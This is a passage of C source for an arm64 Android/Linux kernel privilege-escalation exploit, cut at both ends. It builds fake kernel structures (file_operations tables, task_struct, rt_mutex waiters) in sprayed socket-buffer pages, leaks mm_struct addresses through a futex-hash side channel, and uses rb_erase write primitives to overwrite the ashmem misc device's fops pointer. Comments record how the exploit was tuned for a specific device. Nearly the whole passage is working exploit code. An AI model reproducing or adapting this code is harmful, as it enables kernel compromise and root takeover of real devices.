    return -1;
  }
  attr.size = sizeof(attr);
  attr.sched_flags |= sched_flag_util_clamp_min | sched_flag_util_clamp_max;
#if defined(RMG_DIAG_UCLAMP_NICE_STEP) && RMG_DIAG_UCLAMP_NICE_STEP
  if (attr.sched_nice >= 19) {
    if (trace)
      trace->sched_nice_after = attr.sched_nice;
    errno = ERANGE;
    return -1;
  }
  attr.sched_nice += 1;
#endif
  if (trace) {
    trace->sched_nice_after = attr.sched_nice;
    trace->sched_flags_after = attr.sched_flags;
    trace->set_attempted = 1;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-uclamp-setattr-enter", tid, attr.sched_flags);
#endif
  struct local_sched_attr post_attr;
  memset(&post_attr, 0, sizeof(post_attr));
  post_attr.size = sizeof(post_attr);
  errno = 0;
  long set_ret = syscall(SYS_sched_setattr, tid, &attr, 0);
  int set_errno = errno;
  errno = 0;
  long post_get_ret =
      syscall(SYS_sched_getattr, tid, &post_attr, sizeof(post_attr), 0);
  int post_get_errno = post_get_ret == 0 ? 0 : errno;
  if (trace) {
    trace->set_ret = set_ret;
    trace->set_errno = set_errno;
    trace->post_get_ret = post_get_ret;
    trace->post_get_errno = post_get_errno;
    trace->post_sched_policy = post_attr.sched_policy;
    trace->post_sched_nice = post_attr.sched_nice;
    trace->post_sched_flags = post_attr.sched_flags;
    trace->post_sched_util_min = post_attr.sched_util_min;
    trace->post_sched_util_max = post_attr.sched_util_max;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("sched-uclamp-setattr-return",
                      (unsigned long long)set_ret,
                      (unsigned long long)set_errno);
  rmg_diag_checkpoint("sched-uclamp-post-getattr",
                      (unsigned long long)post_get_ret,
                      (unsigned long long)post_get_errno);
  char post_state_text[160];
  snprintf(post_state_text, sizeof(post_state_text),
           "flags=%llu util=%u/%u",
           (unsigned long long)post_attr.sched_flags,
           post_attr.sched_util_min, post_attr.sched_util_max);
  rmg_diag_checkpoint_text("sched-uclamp-post-state",
                           post_attr.sched_policy,
                           (unsigned long long)(long long)post_attr.sched_nice,
                           post_state_text);
#endif
  errno = set_errno;
  return set_ret;
}

int try_cache_ashmem_path(const char *path) {
  int fd = open(path, O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }

  close(fd);
  snprintf(ashmem_path, sizeof(ashmem_path), "%s", path);
  return 1;
}

int same_rdev_path(const char *path, dev_t rdev) {
  struct stat st;
  if (stat(path, &st) != 0) {
    return 0;
  }
  return S_ISCHR(st.st_mode) && st.st_rdev == rdev;
}

void init_ashmem_path(void) {
  char boot_id[128];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
    close(fd);
    if (n > 0) {
      boot_id[n] = 0;
      boot_id[strcspn(boot_id, "\r\n")] = 0;

      char path[256];
      snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
      if (try_cache_ashmem_path(path)) {
        return;
      }
    }
  }

  struct stat base;
  int have_base = stat("/dev/ashmem", &base) == 0;
  have_base = have_base && S_ISCHR(base.st_mode);
  DIR *dir = opendir("/dev");
  if (dir && have_base) {
    struct dirent *de;
    while ((de = readdir(dir)) != NULL) {
      if (strncmp(de->d_name, "ashmem", 6) != 0 ||
          strcmp(de->d_name, "ashmem") == 0) {
        continue;
      }

      char path[256];
      snprintf(path, sizeof(path), "/dev/%s", de->d_name);
      if (same_rdev_path(path, base.st_rdev) &&
          try_cache_ashmem_path(path)) {
        closedir(dir);
        return;
      }
    }
  }
  if (dir) {
    closedir(dir);
  }
}

int open_ashmem_device(void) {
  return SYSCHK(open(ashmem_path, O_RDWR | O_CLOEXEC));
}

uintptr_t p0_data_alias(uintptr_t image_addr) {
  /* The arm64 linear map is PAGE_OFFSET + FULL physical address. The old
   * form subtracted P0_PHYS_OFFSET before OR-ing with P0_PAGE_OFFSET,
   * which on r9q (P0_PAGE_OFFSET = 0xffffff8000000000, DRAM at 0x80000000)
   * made every alias short exactly 0x80000000: the walk's rb_erase write
   * landed in unrelated physmap RAM 2GB below the target (silently
   * harmless, hence unnoticed), and every physrw address resolved a pfn
   * 0x80000 pages off. */
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = P0_KERNEL_PHYS_LOAD + off;
  return (phys | P0_PAGE_OFFSET);
}

uintptr_t p0_alias_image_offset(uintptr_t data_alias) {
  return (data_alias - P0_PAGE_OFFSET) - P0_KERNEL_PHYS_LOAD;
}

uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr) + slide_p0_offset;
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}

uintptr_t slide_canon_addr(uintptr_t data_alias) {
  return kaslr_base + p0_alias_image_offset(data_alias);
}

uintptr_t canon_addr(uintptr_t image_addr) {
  return text_addr(image_addr);
}

void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF,
        fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  put64(p, off + FOPS_READ_OFF, text_addr(CONFIGFS_READ_FILE_CFI));
  put64(p, off + FOPS_WRITE_OFF, text_addr(CONFIGFS_WRITE_BIN_FILE_CFI));
  put64(p, off + FOPS_READ_ITER_OFF, 0);
  put64(p, off + FOPS_WRITE_ITER_OFF, 0);
  put64(p, off + FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL_CFI));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL_CFI));
  put64(p, off + FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP_CFI));
  put64(p, off + FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN_CFI));
  put64(p, off + FOPS_FLUSH_OFF, 0);
  put64(p, off + FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE_CFI));
  put64(p, off + FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ_CFI));
  put64(p, off + FOPS_SHOW_FDINFO_OFF, text_addr(ASHMEM_SHOW_FDINFO_CFI));
}

static int try_set_ashmem_name_ioctl(int fd, const char *name,
                                     int trace, int phase, size_t pos) {
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  if (trace)
    rmg_diag_checkpoint("cfi-setname-enter", phase, pos);
#else
  (void)trace;
  (void)phase;
  (void)pos;
#endif
  errno = 0;
  int ret = ioctl(fd, ASHMEM_SET_NAME, name);
  int saved_errno = errno;
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  if (trace)
    rmg_diag_checkpoint("cfi-setname-return",
                        (unsigned long long)(long long)ret, saved_errno);
#endif
  errno = saved_errno;
  return ret;
}

static int try_put_blob_no_zeros_internal(int fd,
                                          const unsigned char *blob,
                                          size_t len, int trace) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < len; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[len] = 0;
  return try_set_ashmem_name_ioctl(fd, name, trace, 0, len);
}

int try_put_blob_no_zeros(int fd, const unsigned char *blob, size_t len) {
  return try_put_blob_no_zeros_internal(fd, blob, len, 0);
}

static int try_put_blob_zero_at_internal(int fd,
                                         const unsigned char *blob,
                                         size_t pos, int trace) {
  char name[ASHMEM_NAME_LEN];
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < pos; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[pos] = 0;
  return try_set_ashmem_name_ioctl(fd, name, trace, 1, pos);
}

int try_put_blob_zero_at(int fd, const unsigned char *blob, size_t pos) {
  return try_put_blob_zero_at_internal(fd, blob, pos, 0);
}

static int try_set_ashmem_name_blob_internal(int fd,
                                             const unsigned char *blob,
                                             size_t len, int trace) {
  if (try_put_blob_no_zeros_internal(fd, blob, len, trace) != 0) {
    return -1;
  }

  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] == 0 &&
        try_put_blob_zero_at_internal(fd, blob, i - 1, trace) != 0) {
      return -1;
    }
  }
  return 0;
}

int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
  return try_set_ashmem_name_blob_internal(fd, blob, len, 0);
}

pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}

pid_t clone_leak_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(1);
    }
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t started = mm_diag_now_ms();
    if (mm_diag_active)
      pr_info("mmcollect child start attempt=%d pass=%d pid=%d cpu=%d\n",
              mm_diag_attempt, mm_diag_pass, getpid(), sched_getcpu());
#endif
    kernelsnitch_find_collisions(ks);
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    if (mm_diag_active)
      pr_info("mmcollect child done attempt=%d pass=%d pid=%d cpu=%d elapsed_ms=%llu state=%d\n",
              mm_diag_attempt, mm_diag_pass, getpid(),
              sched_getcpu(),
              (unsigned long long)(mm_diag_now_ms() - started), ks->state);
#endif
    exit(0);
  }
  return child;
}

int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

void kill_child(pid_t child) {
  if (child <= 0) {
    return;
  }
  SYSCHK(kill(child, SIGKILL));
  SYSCHK(waitpid(child, NULL, 0));
}

void close_reclaim_sockets(void) {
  for (int i = 0; i < 2; i++) {
    if (reclaim_sv[i] >= 0) {
      close(reclaim_sv[i]);
      reclaim_sv[i] = -1;
    }
  }
}

static void retain_controlled_reclaim_fd(int fd) {
  if (fd < 0)
    return;
  if (controlled_reclaim_retained_fd_count >=
      CONTROLLED_RECLAIM_RETAINED_FD_MAX) {
    pr_warning("controlled reclaim retained-fd registry full; closing fd=%d\n",
               fd);
    close(fd);
    return;
  }
  controlled_reclaim_retained_fds[controlled_reclaim_retained_fd_count++] = fd;
}

static size_t close_controlled_reclaim_retained_fds(void) {
  size_t count = controlled_reclaim_retained_fd_count;
  for (size_t i = 0; i < count; i++) {
    int fd = controlled_reclaim_retained_fds[i];
    if (fd >= 0)
      close(fd);
    controlled_reclaim_retained_fds[i] = -1;
  }
  controlled_reclaim_retained_fd_count = 0;
  pr_info("controlled reclaim released prior-page mm descriptors=%zu\n",
          count);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("reclaim-prior-page-fds-closed", count, 0);
#endif
  return count;
}

int reclaim_receiver_fd(void) {
  return reclaim_sv[1];
}

void close_ctx_memfds(struct mm_ctx *ctx) {
  for (size_t i = 0; i < ctx->mm_cnt; i++) {
    if (ctx->memfds[i] > 0) {
      close(ctx->memfds[i]);
      ctx->memfds[i] = -1;
    }
  }
}

void free_ctx_storage(struct mm_ctx *ctx) {
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

void cleanup_page_prepare_state(void) {
  close_ctx_memfds(&prepare_ctx);
  close_ctx_memfds(&spray_ctx);
  close_ctx_memfds(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  if (memfd_leak > 0) {
    close(memfd_leak);
    memfd_leak = -1;
  }
  free_ctx_storage(&prepare_ctx);
  free_ctx_storage(&spray_ctx);
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free(skb_buf);
  skb_buf = NULL;
}

int clone_memfd(void) {
  pid_t child = clone_child();
  int fd = open_memfd(child);
  kill_child(child);
  return fd;
}

void prepare_ctxs(void) {
  prepare_ctx.mm_cnt = 32 * mm_objs_per_slab;
  prepare_ctx.childs = calloc(sizeof(pid_t), prepare_ctx.mm_cnt);
  prepare_ctx.memfds = calloc(sizeof(int), prepare_ctx.mm_cnt);

  spray_ctx.mm_cnt = (1 + MM_PARTIALS) * mm_objs_per_slab;
  spray_ctx.childs = calloc(sizeof(pid_t), spray_ctx.mm_cnt);
  spray_ctx.memfds = calloc(sizeof(int), spray_ctx.mm_cnt);

  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(sizeof(pid_t), pre_ctx.mm_cnt);
  pre_ctx.memfds = calloc(sizeof(int), pre_ctx.mm_cnt);

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(sizeof(pid_t), post_ctx.mm_cnt);
  post_ctx.memfds = calloc(sizeof(int), post_ctx.mm_cnt);
}

int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

#if defined(APP_PAYLOAD) && APP_PAYLOAD && \
    defined(SLIDE_P0_OFFSET_CANDIDATES)
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    slide_bank_payload_base = payload_base;
    for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
      unsigned char *p = skb_buf + chunk + SKB_FRAG_BIAS;
      memcpy(p + P0_ORACLE_GATE_PAGE_OFF, "RMG-P0-ORACLE-GATE", 18);
      for (size_t slot = 0; slot < SLIDE_BANK_SLOTS; slot++) {
        uintptr_t parent;
        uintptr_t target;
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
        if (slot == P0_ORACLE_GATE_SLOT) {
          parent = direct_to_page(base);
          target = pipebuf_page_base +
                   P0_ORACLE_GATE_OBJECT_INDEX * PIPE_OBJECT_SIZE;
          p0_gate_page_struct = parent;
        } else if (slot == P0_ORACLE_PROBE_SLOT) {
          uintptr_t direct_addr =
              P0_DATA_ALIAS_CONST(KIMAGE_TEXT_BASE) +
              P0_ORACLE_PROBE_OFFSET;
          parent = direct_to_page(direct_addr);
          target = pipebuf_page_base +
                   P0_ORACLE_GATE_OBJECT_INDEX * PIPE_OBJECT_SIZE +
                   sizeof(struct user_pipe_buffer);
          p0_probe_page_struct = parent;
        } else if (slot == P0_ORACLE_GATE_RESTORE_SLOT) {
          parent = p0_gate_page_struct;
          target = 0;
        } else {
          parent = p0_probe_page_struct;
          target = 0;
        }
#else
        uintptr_t offset = slide_bank_offsets[slot];
        parent = SLIDE_NFULNL_LOGGER_OBJECT + offset;
        target = SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR + offset;
#endif
        slide_bank_parents[slot] = parent;
        slide_bank_targets[slot] = target;
        size_t task_off = SLIDE_BANK_TASK_OFF +
                          slot * SLIDE_BANK_TASK_STRIDE;
        size_t lock_off = SLIDE_BANK_LOCK_OFF +
                          slot * SLIDE_BANK_SLOT_STRIDE;
        size_t waiter_off = lock_off + SLIDE_BANK_WAITER_OFF;
        uintptr_t task = payload_base + task_off;
        uintptr_t lock = payload_base + lock_off;
        uintptr_t waiter = payload_base + waiter_off;

        put32(p, lock_off + 0x00, 0);
        put64(p, lock_off + 0x08, waiter);
        put64(p, lock_off + 0x10, waiter);
        put64(p, lock_off + 0x18, SLIDE_LOCK_OWNER_VALUE);

        put_fake_waiter(p, waiter_off, 1, 0, 0, parent, 0, target, task,
                        lock, SLIDE_FAKE_WAITER_PRIO);

        put32(p, task_off + FAKE_TASK_USAGE_OFF, 0x100);
        put32(p, task_off + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
        put32(p, task_off + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
        put64(p, task_off + FAKE_TASK_TASK_GROUP_OFF, 0);
        put32(p, task_off + FAKE_TASK_PI_LOCK_OFF, 0);
        put64(p, task_off + FAKE_TASK_PI_WAITERS_OFF,
              waiter + FAKE_WAITER_PI_TREE_ENTRY_OFF);
        put64(p, task_off + FAKE_TASK_PI_WAITERS_OFF + 0x08,
              waiter + FAKE_WAITER_PI_TREE_ENTRY_OFF);
        put64(p, task_off + FAKE_TASK_PI_TOP_TASK_OFF, task);
        put64(p, task_off + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
      }
    }
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
    return select_slide_payload_index(P0_ORACLE_GATE_SLOT);
#else
    return select_slide_payload_slot(slide_bank_offsets[0]);
#endif
  }
#endif

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    slide_bank_payload_base = payload_base;
    slide_bank_parents[0] = fake_fops;
    slide_bank_targets[0] = data_addr(ASHMEM_MISC_FOPS);
  }
#endif
  if (payload_mode == PAGE_PAYLOAD_MISC_READ) {
    fake_parent = fake_fops;
    /* canon_addr = the slid KERNEL VIRTUAL address. The rb_erase write
     * target must be the slot misc_open actually reads (kernel virtual
     * .data) - not the physmap alias, whose physical-load model is an
     * untested assumption on this device (see p0_data_alias). */
    fake_right = canon_addr(MISC_FOPS) + FOPS_READ_OFF;
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else if (payload_mode == PAGE_PAYLOAD_MISC_WRITE) {
    fake_parent = fake_fops;
    fake_right = canon_addr(MISC_FOPS) + FOPS_WRITE_OFF;
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else if (payload_mode == PAGE_PAYLOAD_FOPS) {
    fake_parent = fake_fops;
    fake_right = canon_addr(ASHMEM_MISC_FOPS);
    /* The erased rb node must have exactly one child: with both children set,
     * rb_erase takes the Case 4 successor path and walks
     * ashmem_misc.list.prev (miscdevice list links) as an rb tree before
     * writing the walked "successor" into ashmem_misc.fops - a wild walk
     * with panic_on_oops=1. fake_left = 0 keeps rb_erase in Case 1, which
     * stores this node's parent_color (fake_fops) at fake_right directly. */
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    fake_parent = data_addr(ASHMEM_MISC_FOPS) - 8;
    fake_right = fake_fops;
    fake_left = payload_base + LEFT_OFF;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

#ifdef SLIDE_RECLAIM_SCAN_PHASE
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
      unsigned char *p = skb_buf + chunk;
      for (size_t off = SLIDE_RECLAIM_SCAN_PHASE;
           off + 0x20 <= ORDER3_SIZE; off += 0x20) {
        put64(p, off + 0x08, 0x4141000000000000ULL | off);
      }
    }
    return 1;
  }
#endif

  /* rb_erase's one-right-child case gives the required two writes:
   *
   *   node->__rb_parent_color = fake_fops   (parent, RED)
   *   node->rb_right          = TARGET
   *   node->rb_left           = NULL
   *
   * __rb_change_child first stores TARGET into fake_fops->rb_right,
   * i.e. the llseek slot at +0x08 (repaired after the first configfs
   * write). Then right->__rb_parent_color = pc stores fake_fops itself
   * at TARGET, which is ashmem_misc.fops. A non-NULL right child makes
   * rebalance NULL regardless of the RED color. The inverse layout used
   * previously also swapped the global pointer, but overwrote
   * fake_fops->owner with TARGET-8|1; misc_open then crashed in
   * try_module_get on that bogus owner. */
  uintptr_t write_target = canon_addr(ASHMEM_MISC_FOPS);
  uintptr_t write_pc = fake_fops;
  uintptr_t write_right = write_target;
  uintptr_t write_left = 0;
  if (payload_mode == PAGE_PAYLOAD_MISC_READ) {
    write_target = canon_addr(MISC_FOPS) + FOPS_READ_OFF;
    write_right = write_target;
  } else if (payload_mode == PAGE_PAYLOAD_MISC_WRITE) {
    write_target = canon_addr(MISC_FOPS) + FOPS_WRITE_OFF;
    write_right = write_target;
  }
  /* waiter_task = fake_task (on the payload page, not init_task): the walk's
   * [10] get_task_struct increments fake_task->usage (2->3), and [13]
   * put_task_struct decrements (3->2), balanced. pi_top_task = fake_task so
   * rt_mutex_setprio takes the early "nothing changed" exit. */
  uint64_t waiter_task = fake_task;
  uint64_t task_group = text_addr(ROOT_TASK_GROUP);
  uint64_t pi_top_task = fake_task;
  uint32_t waiter_prio = FAKE_WAITER_PRIO;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    write_pc = SLIDE_NFULNL_LOGGER_OBJECT + slide_p0_offset;
    write_right = 0;
    write_left = SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR + slide_p0_offset;
#if defined(SLIDE_USE_FAKE_TASK) && SLIDE_USE_FAKE_TASK
    waiter_task = fake_task;
    task_group = 0;
    pi_top_task = fake_task;
#else
    waiter_task = SLIDE_INIT_TASK + slide_p0_offset;
    task_group = SLIDE_ROOT_TASK_GROUP + slide_p0_offset;
    pi_top_task = SLIDE_INIT_TASK + slide_p0_offset;
#endif
    waiter_prio = SLIDE_FAKE_WAITER_PRIO;
  }

  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk + SKB_FRAG_BIAS;

    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE) {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, SLIDE_LOCK_OWNER_VALUE);
    } else {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    }

    /* W0.tree_entry must be a BLACK root (pc=0, parent=NULL): the walk's
     * [7] rt_mutex_enqueue inserts the stack waiter under W0, and
     * rb_insert_color runs. A RED root (pc=1) causes rb_insert_color to
     * walk to the grandparent = rb_red_parent(NULL) = NULL -> deref -> panic
     * (sabrina bug #8). */
    {
      uintptr_t pi_pc = write_pc;
      uintptr_t pi_r = write_right;
      uintptr_t pi_l = write_left;
      if (getenv("GHOST_TEST")) {
        pi_pc = payload_base + W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF;
        pi_r = 0;
        pi_l = 0;
      }
      put_fake_waiter(p, W0_OFF, 0, 0, 0, pi_pc, pi_r, pi_l,
                      waiter_task, fake_lock, waiter_prio);
    }

#if defined(PAYLOAD_DUAL_LOCK_SCAN) && PAYLOAD_DUAL_LOCK_SCAN
    /* Second fake lock + waiter (for the input-word geometry scan): the
     * route alternates the two lock pointers across every input fdset
     * word. Whichever word the walk's [W+0x38] actually reads, the
     * trylock succeeds and the [7] rb_erase writes the OTHER lock into
     * the walked lock's waiters tree - the canary readback then shows a
     * cross-pointer that identifies the exact word position. */
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      uintptr_t lock_b = payload_base + LOCK_OFF + 0x100;
      uintptr_t w0_b = payload_base + W0_OFF + 0x100;
      put32(p, LOCK_OFF + 0x100, 0);          /* B wait_lock */
      put64(p, LOCK_OFF + 0x108, w0_b);       /* B waiters.rb_node */
      put64(p, LOCK_OFF + 0x110, w0_b);       /* B rb_leftmost */
      put64(p, LOCK_OFF + 0x118, fake_task | 1);
      put_fake_waiter(p, W0_OFF + 0x100, 1, 0, 0,
                      (canon_addr(ASHMEM_MISC_FOPS) - 8) | 1,
                      fake_fops, 0,
                      waiter_task, lock_b, waiter_prio);
    }
#endif

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 2);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      /* pi_waiters empty: the dequeue_pi erase of W0 only consults
       * W0.pi_tree_entry's own fields (parent != NULL so the root is
       * untouched), and enqueue_pi then inserts the stack waiter as the
       * new root/leftmost. Matches the sabrina exploit's layout. */
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 0);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
    } else {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
      put_slide_bank_entry(p, payload_base, 0,
                           slide_bank_parents[0],
                           slide_bank_targets[0]);
#endif
    }
  }
  return 1;
}

static uintptr_t controlled_match_mm_page(
    const struct kernelsnitch_shared_state *state, uintptr_t base) {
  uintptr_t found = (uintptr_t)-1;
  size_t matches = 0;

  for (uintptr_t candidate = base;
       candidate + MM_STRUCT_SZ <= base + ORDER3_SIZE;
       candidate += MM_STRUCT_SZ) {
    size_t hash = futex_hash(state->futex_addrs[0], candidate);
    int equal = 1;
    for (size_t i = 1; i < state->collisions; i++) {
      if (hash != futex_hash(state->futex_addrs[i], candidate)) {
        equal = 0;
        break;
      }
    }
    if (equal) {
      found = candidate;
      matches++;
    }
  }
  return matches == 1 ? found : (uintptr_t)-1;
}

/* Allocate one dead-but-mmgrabbed mm_struct and leak its address. With a
 * page hint, only the 34 candidates in that slab are tested; if the new mm
 * landed elsewhere, retry once with the full KernelSnitch scan. */
static int controlled_leak_mm(int cpu_count, uintptr_t hint,
                              uintptr_t *mm_out, int scan_attempt) {
  uintptr_t current_hint = hint;
  for (int pass = 0; pass < (hint ? 2 : 1); pass++) {
    /* Two-address hint matching has a ~34/4096 false-hit chance per
     * allocation on this futex table; across a full 34-slot group that is
     * enough to accept an fd whose real mm lives on another page, leaving
     * the target slab pinned. Keep all four collision constraints even for
     * hinted page-only matching. */
    size_t collisions = KSNITCH_COLLISIONS;
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    const int timing_hinted = current_hint != 0;
    uint64_t pass_started_ns = 0;
    uint64_t stage_started_ns = 0;
    uint64_t setup_us = 0;
    uint64_t clone_us = 0;
    uint64_t memfd_us = 0;
    uint64_t wait_us = 0;
    uint64_t child_span_us = 0;
    uint64_t collision_us = 0;
    uint64_t hint_match_us = 0;
    uint64_t brute_force_us = 0;
    uint64_t cleanup_us = 0;
    int timing_wait_ok = 0;
    int timing_collision_ok = 0;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-pass-start", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    pass_started_ns = controlled_mm_timing_now_ns();
    stage_started_ns = pass_started_ns;
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    uint64_t setup_started = mm_diag_now_ms();
    mm_diag_active = 1;
    mm_diag_attempt = scan_attempt;
    mm_diag_pass = pass;
    pr_info("mmcollect stage=setup-start attempt=%d pass=%d hinted=%d\n",
            scan_attempt, pass, current_hint != 0);
#endif
    ks = kernelsnitch_setup(
        MM_STRUCT_SZ, MM_ORDER, cpu_count, collisions, 0, 0);
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    ks->diagnostic_attempt = scan_attempt;
#endif
    kernelsnitch_set_profile(ks, 512, 64, 8);
#if RMG_DIAG_CONTROLLED_MM_TIMING_TRACE
    setup_us = controlled_mm_timing_lap_us(&stage_started_ns);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("mmcollect-setup-done", scan_attempt, pass);
#endif
#if RMG_DIAG_CONTROLLED_MM_TRACE_ACTIVE
    pr_info("mmcollect stage=setup-done attempt=%d pass=%d elapsed_ms=%llu\n",
            scan_attempt, pass,
